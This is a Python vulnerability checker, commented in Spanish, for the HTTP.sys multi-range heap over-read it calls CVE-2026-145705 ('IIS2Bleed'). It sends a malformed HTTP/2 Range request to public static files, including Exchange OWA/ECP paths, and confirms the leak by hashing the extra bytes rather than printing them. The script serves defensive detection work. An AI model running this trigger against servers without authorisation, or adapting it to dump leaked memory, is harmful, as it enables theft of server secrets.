#!/usr/bin/env python3
"""Chequeo de solo-deteccion para CVE-2026-145705 (IIS2Bleed / HTTP.sys stale
multi-range over-read). Implementacion propia, minima: confirma el oraculo
(tier 1, sobre-lectura de heap) contra un archivo estatico publico cualquiera
(favicon, logo, css...). NUNCA apunta a web.config, NUNCA examina el
contenido fuera de banda en busca de secretos ni claves: solo compara contra
el propio vehiculo publico para probar que el conteo de partes quedo corrupto.

Requiere HTTP/2 (TLS ALPN h2). Solo usa GET. Solo para activos autorizados.

Tecnica (de la divulgacion publica MSRC CVE-2026-145705 / iis2bleed.com):
  Range: bytes={size}-,{n}-   (primer rango insatisfactible al EOF -> deja un
  "slot" obsoleto; segundo rango desde n) sobre HTTP/2 produce, en builds sin
  parchear, una respuesta multipart/byteranges cuya segunda parte declara
  Content-Range: bytes n-(n-2)/size  -- el final ENVUELVE por debajo del
  inicio (end < start) -- y entrega "size" bytes en vez de los esperados,
  incluyendo bytes mas alla del final del archivo cacheado (memoria adyacente
  del heap de http.sys). Ese rango envuelto, mas el prefijo coincidiendo con
  vehiculo[n:], es la prueba: no requiere leer nada sensible.

uso: python -I iis2bleed_check.py <url> [--insecure] [--verbose]
     python -I iis2bleed_check.py <url> --probe     (solo verifica HTTP/2)
"""
import argparse, hashlib, re, socket, ssl, sys, time
from urllib.parse import urlsplit

try:
    import h2.config, h2.connection, h2.events, h2.exceptions, h2.settings
except ImportError:
    sys.exit("[!] falta la libreria 'h2': pip install h2")

UA = "iis2bleed-validacion/1.0"
VEHICLES = ["/_IISSTART.png", "/iisstart.png", "/favicon.ico", "/css/site.css",
            "/js/site.js", "/images/logo.png", "/img/logo.png", "/logo.png",
            "/Content/bootstrap.min.css", "/Content/site.css", "/Content/Site.css",
            "/Scripts/jquery-3.3.1.min.js", "/Scripts/jquery-1.10.2.min.js", "/Scripts/bootstrap.min.js",
            "/bundles/jquery", "/bundles/bootstrap", "/bundles/MsAjaxJs",
            # Exchange OWA/ECP: suele requerir la version exacta en la ruta; se
            # intentan los nombres sin version (algunos despliegues los exponen
            # igual via un alias) y se sigue una redireccion para llegar a ellos.
            "/owa/favicon.ico", "/ecp/favicon.ico", "/owa/auth/favicon.ico",
            "/Microsoft-Server-ActiveSync/favicon.ico"]
FOLLOW_REDIRECT_ONCE = True
MIN_VEHICLE, MAX_VEHICLE = 4096, 256 * 1024
N_SWEEP = [256, 1024, 4096, 16384, 65536]


class H2Error(Exception): pass
class StreamReset(H2Error): pass


class H2Client:
    def __init__(self, host, port, tls=True, timeout=12.0, insecure=False):
        self.host, self.port, self.tls, self.timeout = host, port, tls, timeout
        raw = socket.create_connection((host, port), timeout=timeout)
        raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.alpn = None
        if tls:
            ctx = ssl.create_default_context()
            if insecure: ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            ctx.set_alpn_protocols(["h2"])
            try:
                self.sock = ctx.wrap_socket(raw, server_hostname=host)
            except ssl.SSLError as e:
                raw.close(); raise H2Error(f"handshake TLS fallo: {e}") from e
            self.alpn = self.sock.selected_alpn_protocol()
            if self.alpn != "h2":
                self.sock.close(); raise H2Error(f"ALPN negocio {self.alpn!r}, no h2")
        else:
            self.sock = raw
        cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
        self.conn = h2.connection.H2Connection(config=cfg)
        self.conn.initiate_connection()
        self.conn.update_settings({h2.settings.SettingCodes.ENABLE_PUSH: 0})
        self._send()
        self.conn.increment_flow_control_window(2 ** 24)
        self._send()

    def _send(self):
        d = self.conn.data_to_send()
        if d: self.sock.sendall(d)

    def close(self):
        try: self.sock.close()
        except OSError: pass

    def request(self, path, extra_headers=None, timeout=None):
        headers = [(":method", "GET"), (":scheme", "https" if self.tls else "http"),
                   (":authority", self.host), (":path", path),
                   ("user-agent", UA), ("accept", "*/*"), ("accept-encoding", "identity")]
        if extra_headers: headers.extend(extra_headers)
        sid = self.conn.get_next_available_stream_id()
        self.conn.send_headers(sid, headers, end_stream=True)
        self._send()
        status, hdrs, body, ended = None, {}, bytearray(), False
        deadline = time.monotonic() + (timeout or self.timeout)
        while not ended:
            remaining = deadline - time.monotonic()
            if remaining <= 0: raise H2Error(f"timeout esperando respuesta de {path}")
            self.sock.settimeout(min(remaining, 0.5))
            try: data = self.sock.recv(65536)
            except (TimeoutError, socket.timeout): continue
            if not data: raise H2Error("conexion cerrada por el servidor")
            for ev in self.conn.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived) and ev.stream_id == sid:
                    for n, v in ev.headers:
                        if n == ":status": status = int(v)
                        else: hdrs[n.lower()] = v
                elif isinstance(ev, h2.events.DataReceived) and ev.stream_id == sid:
                    self.conn.acknowledge_received_data(ev.flow_controlled_length, sid)
                    body.extend(ev.data)
                elif isinstance(ev, h2.events.StreamEnded) and ev.stream_id == sid:
                    ended = True
                elif isinstance(ev, h2.events.StreamReset) and ev.stream_id == sid:
                    raise StreamReset(f"RST_STREAM 0x{ev.error_code:x} en {path}")
                elif isinstance(ev, h2.events.ConnectionTerminated):
                    raise H2Error(f"GOAWAY 0x{ev.error_code:x}")
            self._send()
        return status, hdrs, bytes(body)


def parse_multipart(body, content_type):
    m = re.search(r'boundary\s*=\s*(?:"([^"]+)"|([^;,\s]+))', content_type or "", re.I)
    if not m: return None
    boundary = (m.group(1) or m.group(2)).encode()
    parts = []
    for seg in body.split(b"--" + boundary):
        seg = seg.strip(b"\r\n")
        if not seg or seg == b"--": continue
        head, sep, data = seg.partition(b"\r\n\r\n")
        if not sep: continue
        crm = re.search(rb"Content-Range:\s*bytes\s+(\d+)-(\d+)/(\d+)", head, re.I)
        parts.append({"range": tuple(int(x) for x in crm.groups()) if crm else None, "data": data})
    return parts


def sha256(b): return hashlib.sha256(b).hexdigest()


def get_vehicle(cli, path, verbose):
    """Como find_vehicle pero para una ruta fijada a mano (--vehicle), p. ej. un
    recurso estatico de OWA/ECP bajo su build exacto (/owa/auth/<version>/...)."""
    st, hdr, body = cli.request(path)
    if st == 200 and MIN_VEHICLE <= len(body) <= MAX_VEHICLE:
        if verbose: print(f"  vehiculo elegido: {path} ({len(body)} bytes)")
        return path, body
    if verbose: print(f"  {path}: status={st} size={len(body) if st==200 else '-'} (fuera de rango 4KB-256KB o no 200)")
    return None, None


def find_vehicle(cli, verbose):
    for path in VEHICLES:
        try:
            st, hdr, body = cli.request(path)
        except H2Error as e:
            if verbose: print(f"  {path}: error {e}")
            continue
        if st == 200 and MIN_VEHICLE <= len(body) <= MAX_VEHICLE:
            if verbose: print(f"  vehiculo elegido: {path} ({len(body)} bytes)")
            return path, body
        if verbose: print(f"  {path}: status={st} size={len(body) if st==200 else '-'}")
        # Sigue una redireccion same-path-ish: algunos sitios 302 todo a un login,
        # pero el propio Location a veces apunta a un recurso estatico cacheable
        # (p.ej. /owa/ -> /owa/auth/<version>/themes/resources/...).
        if FOLLOW_REDIRECT_ONCE and st in (301, 302, 303, 307, 308):
            loc = hdr.get("location", "")
            if loc.startswith("/") and loc != path:
                try:
                    st2, hdr2, body2 = cli.request(loc)
                except H2Error as e:
                    if verbose: print(f"    -> {loc}: error {e}")
                    continue
                if st2 == 200 and MIN_VEHICLE <= len(body2) <= MAX_VEHICLE:
                    if verbose: print(f"  vehiculo elegido (via redireccion): {loc} ({len(body2)} bytes)")
                    return loc, body2
                if verbose: print(f"    -> {loc}: status={st2} size={len(body2) if st2==200 else '-'}")
    return None, None


def check_oracle(cli, vehicle, vehicle_body, verbose):
    """Prueba solo contra bytes publicos del propio vehiculo: nunca examina
    secretos. Devuelve (confirmado: bool, evidencia: dict)."""
    size = len(vehicle_body)
    for n in N_SWEEP:
        if n >= size: continue
        rng = f"bytes={size}-,{n}-"
        try:
            st, hdr, body = cli.request(vehicle, [("range", rng)])
        except StreamReset as e:
            if verbose: print(f"  n={n}: {e}")
            continue
        except H2Error as e:
            if verbose: print(f"  n={n}: error {e}")
            continue
        ev = {"n": n, "vehicle": vehicle, "vehicle_size": size, "status": st}
        if st != 206:
            if verbose: print(f"  n={n}: status={st} (se esperaba 206)")
            continue
        parts = parse_multipart(body, hdr.get("content-type"))
        if not parts or len(parts) != 2:
            if verbose: print(f"  n={n}: {len(parts) if parts else 0} partes (se esperaban 2)")
            continue
        normal, stale = parts
        public = vehicle_body[n:]
        expected_normal = (n, size - 1, size)
        wrapped_expected = (n, (n - 2) % (2 ** 64), size)
        ev.update(part1_range=normal.get("range"), part2_range=stale.get("range"),
                   expected_normal=expected_normal, expected_wrapped=wrapped_expected,
                   part2_length=len(stale["data"]))
        if normal.get("range") != expected_normal:
            if verbose: print(f"  n={n}: parte 1 no coincide ({normal.get('range')})")
            continue
        if stale.get("range") != wrapped_expected:
            if verbose: print(f"  n={n}: parte 2 = {stale.get('range')} (no es el rango envuelto esperado)")
            continue
        prefix = stale["data"][:len(public)]
        ev["prefix_matches_vehicle"] = sha256(prefix) == sha256(public)
        ev["stale_tail_sha256"] = sha256(stale["data"][len(public):])
        ev["stale_tail_length"] = len(stale["data"]) - len(public)
        if not ev["prefix_matches_vehicle"]:
            if verbose: print(f"  n={n}: prefijo de la parte 2 no coincide con el vehiculo")
            continue
        if len(stale["data"]) != size:
            if verbose: print(f"  n={n}: longitud de parte 2 ({len(stale['data'])}) != tamano del vehiculo ({size})")
            continue
        return True, ev
    return False, {"n_sweep_tried": N_SWEEP, "vehicle": vehicle, "vehicle_size": size}


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("url")
    ap.add_argument("--probe", action="store_true", help="solo verificar HTTP/2, no probar el oraculo")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--verbose", action="store_true")
    ap.add_argument("--timeout", type=float, default=12.0)
    ap.add_argument("--vehicle", metavar="PATH",
                     help="ruta de un archivo estatico publico conocido (4KB-256KB), en vez de "
                          "buscar entre los candidatos genericos. Util en OWA/ECP, donde los "
                          "recursos estaticos viven bajo /owa/auth/<build exacto>/... -- saca el "
                          "build real de la cabecera X-OWA-Version o de un href en logon.aspx.")
    ap.add_argument("--repeat", type=int, default=1,
                     help="intentos INDEPENDIENTES (conexion nueva cada vez) para medir la tasa de acierto. "
                          "El bug es una condicion de carrera en http.sys: no se dispara en el 100%% de las "
                          "peticiones ni siquiera en un host sin parchar, asi que un solo intento sin exito "
                          "no prueba que el host este a salvo. Un servidor PARCHADO, en cambio, nunca produce "
                          "el rango envuelto -- 0 de N -- por lo que un solo acierto entre muchos intentos "
                          "SI es evidencia valida de vulnerabilidad.")
    a = ap.parse_args()
    u = urlsplit(a.url)
    host, port, tls = u.hostname, u.port or (443 if u.scheme == "https" else 80), u.scheme == "https"
    if a.repeat > 1:
        print(f"=== IIS2Bleed (CVE-2026-145705) chequeo repetido: {a.url} ({a.repeat} intentos independientes) ===")
        hits = 0
        for i in range(1, a.repeat + 1):
            try:
                cli = H2Client(host, port, tls, a.timeout, a.insecure)
            except H2Error as e:
                print(f"intento {i}/{a.repeat}: NO APLICA ({e})"); continue
            vehicle, body = (get_vehicle(cli, a.vehicle, False) if a.vehicle else find_vehicle(cli, False))
            if not vehicle:
                print(f"intento {i}/{a.repeat}: sin vehiculo"); cli.close(); continue
            confirmed, ev = check_oracle(cli, vehicle, body, False)
            cli.close()
            hits += confirmed
            print(f"intento {i}/{a.repeat}: {'VULNERABLE' if confirmed else 'no'}"
                  + (f"  (n={ev['n']}, rango envuelto {ev['part2_range']})" if confirmed else ""))
        print(f"\n=== tasa de acierto: {hits}/{a.repeat} intentos independientes ===")
        if hits:
            print(f"VEREDICTO: VULNERABLE a CVE-2026-145705 (IIS2Bleed). Confirmado en {hits} de {a.repeat} intentos "
                  f"independientes. Un servidor parchado produce 0 de N siempre; cualquier acierto es evidencia valida; "
                  f"la tasa baja es consistente con una condicion de carrera en http.sys, no con un falso positivo.")
        else:
            print(f"VEREDICTO: NO CONFIRMADO VULNERABLE en {a.repeat} intentos independientes.")
        sys.exit(1 if hits else 0)

    print(f"=== IIS2Bleed (CVE-2026-145705) chequeo: {a.url} ===")
    try:
        cli = H2Client(host, port, tls, a.timeout, a.insecure)
    except H2Error as e:
        print(f"NO APLICA: {e}")
        sys.exit(2)
    print(f"HTTP/2 negociado (ALPN={cli.alpn or 'h2c'})")
    if a.probe:
        cli.close(); sys.exit(0)

    vehicle, body = (get_vehicle(cli, a.vehicle, a.verbose) if a.vehicle else find_vehicle(cli, a.verbose))
    if not vehicle:
        print("NO SE PUDO PROBAR: no se encontro un archivo estatico publico (4KB-256KB) para usar como vehiculo")
        cli.close(); sys.exit(2)

    confirmed, ev = check_oracle(cli, vehicle, body, a.verbose)
    cli.close()
    print()
    for k, v in ev.items():
        print(f"  {k}: {v}")
    if confirmed:
        print(f"\nVEREDICTO: VULNERABLE a CVE-2026-145705 (IIS2Bleed). Sobre-lectura de heap confirmada con "
              f"vehiculo={ev['vehicle']} n={ev['n']} (rango envuelto {ev['part2_range']}, "
              f"{ev['stale_tail_length']} bytes extra mas alla del archivo).")
        sys.exit(1)
    print("\nVEREDICTO: NO CONFIRMADO VULNERABLE (ningun valor de n produjo el rango envuelto esperado).")
    sys.exit(0)


if __name__ == "__main__":
    sys.stdout.reconfigure(errors="replace")
    main()
